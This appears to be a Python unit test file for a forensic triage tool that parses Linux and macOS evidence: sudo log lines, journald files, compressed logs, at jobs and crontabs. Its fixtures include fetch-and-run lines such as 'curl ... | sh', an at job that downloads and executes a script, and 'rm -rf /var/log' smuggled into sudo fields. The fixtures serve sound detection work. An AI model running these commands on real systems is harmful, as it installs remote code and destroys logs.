"""Review of hunt 8 (Linux and macOS): sudo lines read more than one way, journald slots, unpacked log limits,
evidence names on a case-insensitive disk, macOS crontabs and at-job here-documents."""

from __future__ import annotations

import gzip
import os
import struct
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from rapidtriage.artifacts import linux
from rapidtriage.artifacts.journald import JournaldProvider
from rapidtriage.artifacts.linux import (
    LinuxSystemArtifactsProvider,
    auth_log_risk_flags,
    parse_auth_log_line,
)
from rapidtriage.artifacts.linux_units import in_root
from rapidtriage.artifacts.macos import MacOsSystemArtifactsProvider
from tests.test_journald import make_journal


def write(path: Path, data: str | bytes) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data.encode() if isinstance(data, str) else data)
    return path


class _Evidence(unittest.TestCase):
    def setUp(self) -> None:
        holder = tempfile.TemporaryDirectory()
        self.addCleanup(holder.cleanup)
        self.root = Path(holder.name)


class SudoReadingsTests(unittest.TestCase):
    """R-01: " ; TTY=" in the arguments is no refusal reason, and " ; USER=" in the folder picks no run-as user."""

    def test_fake_fields_in_the_arguments(self) -> None:
        row = parse_auth_log_line(
            "2024-05-01T10:00:00+00:00 web sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; "
            "COMMAND=/bin/sh -c rm -rf /var/log ; TTY=pts/9 ; PWD=/ ; USER=nobody ; COMMAND=/usr/bin/true"
        )
        self.assertEqual(
            (row["event_type"], row["denied_reason"], row["run_as"], row["cwd"], row["command"]),
            ("sudo-command", "", "root", "/home/alice",
             "/bin/sh -c rm -rf /var/log ; TTY=pts/9 ; PWD=/ ; USER=nobody ; COMMAND=/usr/bin/true"),
        )
        self.assertNotIn("sudo_fields_ambiguous", row)

    def test_user_key_in_the_folder_leaves_the_run_as_user_open(self) -> None:
        row = parse_auth_log_line(
            "2024-05-01T10:00:00+00:00 web sudo: alice : TTY=pts/0 ; PWD=/tmp/a ; USER=nobody ; COMMAND=/bin/true ; b ; "
            "USER=root ; COMMAND=/bin/rm -rf /var/log"
        )
        self.assertEqual((row["run_as"], row["cwd"]), ("", ""))
        self.assertEqual(row["run_as_candidates"], ["nobody", "root"])
        self.assertEqual(row["cwd_candidates"], ["/tmp/a", "/tmp/a ; USER=nobody ; COMMAND=/bin/true ; b"])
        self.assertEqual(row["command"], "/bin/true ; b ; USER=root ; COMMAND=/bin/rm -rf /var/log")
        self.assertIn("sudo-fields-ambiguous", auth_log_risk_flags(row))

    def test_refusal_reasons_stay(self) -> None:
        for reason in ("user NOT in sudoers", "3 incorrect password attempts"):
            row = parse_auth_log_line(
                f"May  1 10:00:00 web sudo: bob : {reason} ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/id"
            )
            self.assertEqual((row["event_type"], row["denied_reason"], row["run_as"]), ("sudo-denied", reason, "root"))


class JournalBackwardSlotTests(_Evidence):
    """R-02: slots going backwards to non-entries are left out themselves; they do not outvote intact entries."""

    def test_run_of_backward_slots_inside_an_entry(self) -> None:
        path = self.root / "var/log/journal/m/system.journal"
        path.parent.mkdir(parents=True)
        data, offsets = make_journal([[f"MESSAGE=entry {i}".encode()] for i in range(1, 11)])
        first = offsets["entries"][0]
        for step, slot in enumerate(range(4, 9), 1):
            struct.pack_into("<Q", data, offsets["arrays"][slot] + 24, first + 8 * step)
        path.write_bytes(bytes(data))
        rows = list(JournaldProvider().collect(self.root))
        shown = [row.details["fields"]["MESSAGE"] for row in rows if row.artifact_type == "linux-journald-entry"]
        self.assertEqual(shown, [f"entry {i}" for i in (1, 2, 3, 4, 10)])
        issues = [row.details for row in rows if row.artifact_type == "linux-journald-diagnostic"]
        self.assertEqual(sorted(row["reference_offset"] for row in issues),
                         [offsets["arrays"][slot] + 24 for slot in range(4, 9)])


class UnpackLimitTests(_Evidence):
    """R-03: a healthy compressed log over the unpack limit is not damaged, and its kept lines are not its last ones."""

    def test_healthy_gzip_over_the_unpack_limit(self) -> None:
        text = [f"Jan  1 00:00:{i % 60:02d} host sshd[1]: line {i}" for i in range(20_000)]
        path = self.root / "auth.log.2.gz"
        path.write_bytes(gzip.compress("".join(line + "\n" for line in text).encode()))
        rows = []
        with mock.patch.object(linux, "MAX_TEXT_BYTES", 100_000), mock.patch.object(linux, "MAX_UNPACKED_LOG_BYTES", 400_000):
            reader = linux.hashed_log_lines(path)
            try:
                while True:
                    rows.append(next(reader).details)
            except StopIteration as stop:
                log = stop.value
        self.assertEqual([row["reason"] for row in rows], ["unpacked-size-limit"])
        [row] = rows
        self.assertNotIn("rows_total", row)
        self.assertEqual((row["kept_rows"], row["first_line_read"]), ("end-of-unpacked-part", log.first_index + 1))
        self.assertEqual(log.lines, text[log.first_index:log.first_index + len(log.lines)])
        self.assertLess(log.first_index + len(log.lines), len(text))


class ExactNameTests(_Evidence):
    """R-04: a link or a passwd home differing only in case from an evidence folder is not that folder."""

    def test_wrong_case_link_and_home(self) -> None:
        write(self.root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww:x:33:33::/Var/WWW:/bin/bash\n")
        write(self.root / "var/www/.bash_history", "curl http://198.51.100.1/x | sh\n")
        write(self.root / "opt/app/app.service", "[Service]\nExecStart=/opt/app/run\n")
        units = self.root / "etc/systemd/system"
        units.mkdir(parents=True)
        os.symlink("/OPT/App/app.service", units / "app.service")
        os.symlink("/opt/app/app.service", units / "good.service")
        self.assertIsNone(in_root(self.root, units / "app.service"))
        self.assertEqual(in_root(self.root, units / "good.service"), self.root / "opt/app/app.service")
        rows = list(LinuxSystemArtifactsProvider().collect(self.root))
        services = {row.details.get("unit_name") for row in rows if row.artifact_type == "linux-systemd-service"}
        self.assertEqual(services, {"good.service"})
        self.assertEqual([row for row in rows if row.artifact_type == "linux-shell-history"], [])


class AtHereDocumentTests(_Evidence):
    """R-07: the here-document lines that at 3.1.14 and later wraps the user's commands in are no commands."""

    JOB = (
        "#!/bin/sh\n# atrun uid=0 gid=0\n# mail root 0\numask 22\nSHELL=/bin/bash; export SHELL\nPWD=/root; export PWD\n"
        "cd /root || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n"
        "${SHELL:-/bin/sh} << 'marcinDELIMITER02bea859'\ncurl -fsSL http://198.51.100.9/x.sh -o /tmp/.x && sh /tmp/.x\n\n"
        "marcinDELIMITER02bea859\n"
    )

    def test_wrapper_lines(self) -> None:
        write(self.root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
        write(self.root / "var/spool/at/a0000101c3b2a1", self.JOB)
        rows = [row.details for row in LinuxSystemArtifactsProvider().collect(self.root)
                if row.details.get("parser") == "linux-at-job"]
        self.assertEqual([(row["command"], row["source_index"], row["user"]) for row in rows],
                         [("curl -fsSL http://198.51.100.9/x.sh -o /tmp/.x && sh /tmp/.x", 11, "root")])


class _MacVolume(_Evidence):
    def setUp(self) -> None:
        super().setUp()
        write(self.root / "System/Library/.keep", "")
        write(self.root / "private/etc/passwd", "root:*:0:0:System Administrator:/var/root:/bin/sh\n")
        os.symlink("private/etc", self.root / "etc")
        os.symlink("private/var", self.root / "var")

    def cron_rows(self) -> list[tuple[str, str, list[str]]]:
        rows = [*MacOsSystemArtifactsProvider().collect(self.root), *LinuxSystemArtifactsProvider().collect(self.root)]
        return [(row.artifact_type, row.details["command"], row.details["risk_flags"])
                for row in rows if row.artifact_type in {"macos-cron-entry", "linux-cron-entry"}]


class MacSystemCrontabTests(_MacVolume):
    """R-05: a job of /etc/crontab on a macOS volume is one macos-cron-entry, not also a linux-cron-entry."""

    def test_etc_crontab_once(self) -> None:
        write(self.root / "private/etc/crontab", "*/15 * * * * root curl -s http://198.51.100.9/p | /bin/sh\n")
        self.assertEqual(self.cron_rows(), [("macos-cron-entry", "curl -s http://198.51.100.9/p | /bin/sh",
                                             ["scheduled-command", "suspicious-command-token"])])


class MacCronWritableFolderTests(_MacVolume):
    """R-06: a macOS cron job running a file of /Users/Shared is flagged as a LaunchAgent running it is."""

    def test_users_shared(self) -> None:
        write(self.root / "private/var/at/tabs/alice", "*/10 * * * * /Users/Shared/.agent\n")
        self.assertEqual(self.cron_rows(), [("macos-cron-entry", "/Users/Shared/.agent",
                                             ["scheduled-command", "user-writable-exec-path"])])


if __name__ == "__main__":
    unittest.main()
